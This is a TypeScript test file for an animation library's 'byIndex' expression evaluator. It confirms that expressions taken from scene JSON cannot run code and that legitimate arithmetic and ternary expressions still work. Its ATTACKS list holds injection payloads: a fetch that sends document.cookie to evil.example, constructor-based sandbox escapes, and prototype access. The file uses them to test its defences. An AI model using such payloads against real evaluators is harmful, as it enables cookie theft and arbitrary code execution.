import { afterEach, describe, expect, it, vi } from 'vitest';

import { SceneShape } from '$lib';
import { AnimationBuilder } from '$lib/animations/animationBuilder.ts';

function builder(data: Record<string, unknown> = {}): any {
	const context = {
		preset: { preset: {} },
		getAllData: () => data,
		getData: (key: string) => data[key]
	};
	const engine = { createTimeline: () => ({}) };
	return new AnimationBuilder(context as any, engine as any);
}

function opacityFor(
	expression: string,
	data: Record<string, unknown> = {},
	fallbackValue?: unknown
) {
	const vars = builder(data).resolveTweenVars({
		opacity: { type: 'byIndex', expression, fallbackValue }
	});
	return vars.opacity as (index: number) => unknown;
}

function sceneWith(expression: string) {
	return {
		id: 's',
		settings: { width: 100, height: 100, duration: 2, fps: 30 },
		assets: [],
		layers: [
			{
				id: 'l',
				components: [
					{
						id: 't',
						type: 'TEXT',
						text: 'hi',
						timeline: { startAt: 0, endAt: 2 },
						appearance: {
							x: 0,
							y: 0,
							width: 100,
							height: 100,
							text: {
								fontFamily: 'Arial',
								fontSize: { value: 20, unit: 'px' },
								color: '#fff',
								textAlign: 'center'
							}
						},
						animations: {
							list: [
								{
									id: 'a',
									name: 'a',
									startAt: 0,
									animation: {
										id: 'p',
										timeline: [
											{
												tweens: [
													{
														method: 'to',
														vars: { opacity: { type: 'byIndex', expression }, duration: 1 }
													}
												]
											}
										]
									}
								}
							]
						}
					}
				]
			}
		]
	};
}

// Code a foreign scene could carry in a byIndex expression.
const ATTACKS = [
	"(globalThis.__byIndexPwned = 'ran', 1)",
	"fetch('https://evil.example/?c=' + document.cookie)",
	"index.constructor.constructor('globalThis.__byIndexPwned = 1')()",
	"data.constructor.constructor('globalThis.__byIndexPwned = 1')()",
	'data.__proto__',
	'this',
	'window',
	'(() => 1)()'
];

describe('byIndex expressions from scene JSON', () => {
	afterEach(() => {
		delete (globalThis as any).__byIndexPwned;
		vi.restoreAllMocks();
	});

	it.each(ATTACKS)('never runs code: %s', (expression) => {
		vi.spyOn(console, 'warn').mockImplementation(() => {});
		const fetchSpy = vi.fn();
		vi.stubGlobal('fetch', fetchSpy);
		try {
			const value = opacityFor(expression, {}, 0.5);
			const results = [0, 1, 2].map((i) => value(i));
			expect((globalThis as any).__byIndexPwned).toBeUndefined();
			expect(fetchSpy).not.toHaveBeenCalled();
			expect(results).toEqual([0.5, 0.5, 0.5]);
		} finally {
			vi.unstubAllGlobals();
		}
	});

	it.each(ATTACKS)('the scene schema rejects: %s', (expression) => {
		expect(SceneShape.safeParse(sceneWith(expression)).success).toBe(false);
	});

	// Every byIndex form documented in the repo (schema docs), plus the shapes those
	// examples combine: index and data reads, arithmetic, comparisons, logic, ternaries.
	it.each([
		['index % 2 === 0 ? 100 : 50', {}, [100, 50, 100, 50]],
		['data.baseValue + index * 10', { baseValue: 5 }, [5, 15, 25, 35]],
		['index * 0.1', {}, [0, 0.1, 0.2, 0.30000000000000004]],
		['-index * 20 + 100', {}, [100, 80, 60, 40]],
		['(index + 1) / 4', {}, [0.25, 0.5, 0.75, 1]],
		['index < 2 && data.on ? 1 : 0', { on: true }, [1, 1, 0, 0]],
		['index > 2 || !data.on ? "end" : "start"', { on: true }, ['start', 'start', 'start', 'end']],
		[
			'index !== 1 ? data.colors[index % 2] : data.style.accent',
			{ colors: ['#f00', '#0f0'], style: { accent: '#00f' } },
			['#f00', '#00f', '#f00', '#0f0']
		],
		['data["base value"] - index', { 'base value': 3 }, [3, 2, 1, 0]],
		['Math.max(0, 1 - index * 0.5)', {}, [1, 0.5, 0, 0]],
		['Math.round(Math.sin(index) * 100)', {}, [0, 84, 91, 14]],
		['index >= 1 ? Math.PI : 0', {}, [0, Math.PI, Math.PI, Math.PI]]
	])('evaluates %s like JavaScript', (expression, data, expected) => {
		const value = opacityFor(expression, data);
		expect([0, 1, 2, 3].map((i) => value(i))).toEqual(expected);
		expect(SceneShape.safeParse(sceneWith(expression)).success).toBe(true);
	});

	it('uses the fallback when a data path is missing', () => {
		const value = opacityFor('data.missing.deep + index', {}, 7);
		vi.spyOn(console, 'warn').mockImplementation(() => {});
		expect(value(0)).toBe(7);
	});
});
